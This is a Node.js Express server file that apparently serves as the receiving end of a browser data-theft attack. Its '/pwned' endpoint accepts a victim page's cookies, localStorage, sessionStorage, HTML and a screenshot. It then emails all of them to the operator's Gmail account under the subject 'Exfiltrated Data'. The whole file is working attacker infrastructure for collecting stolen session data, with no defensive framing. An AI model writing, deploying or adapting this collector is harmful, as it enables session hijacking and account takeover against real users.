const express = require('express');
const nodemailer = require('nodemailer');
const app = express();
app.use(express.json({ limit: '50mb' }));

// Read credentials from environment variables (safer)
const EMAIL = process.env.EMAIL;
const APP_PASSWORD = process.env.APP_PASSWORD;

if (!EMAIL || !APP_PASSWORD) {
  console.error('Missing EMAIL or APP_PASSWORD environment variables');
  process.exit(1);
}

app.post('/pwned', async (req, res) => {
  try {
    const data = req.body;

    // Build plain text body
    let body = `URL: ${data.url || 'N/A'}\n\n`;
    body += `Cookies: ${data.cookies || 'N/A'}\n\n`;
    body += `localStorage:\n${JSON.stringify(data.localStorage, null, 2)}\n\n`;
    body += `sessionStorage:\n${JSON.stringify(data.sessionStorage, null, 2)}\n\n`;
    body += `HTML (first 5000 chars):\n${(data.html || '').slice(0, 5000)}`;

    // Create transporter
    const transporter = nodemailer.createTransport({
      service: 'gmail',
      auth: { user: EMAIL, pass: APP_PASSWORD }
    });

    const mailOptions = {
      from: EMAIL,
      to: EMAIL,
      subject: '📸 Exfiltrated Data',
      text: body,
    };

    // Attach screenshot if present
    if (data.canvas) {
      mailOptions.attachments = [{
        filename: 'screenshot.png',
        content: data.canvas.split(',')[1],
        encoding: 'base64'
      }];
    }

    await transporter.sendMail(mailOptions);
    res.status(200).send('OK');
  } catch (err) {
    console.error(err);
    res.status(500).send('Error: ' + err.message);
  }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));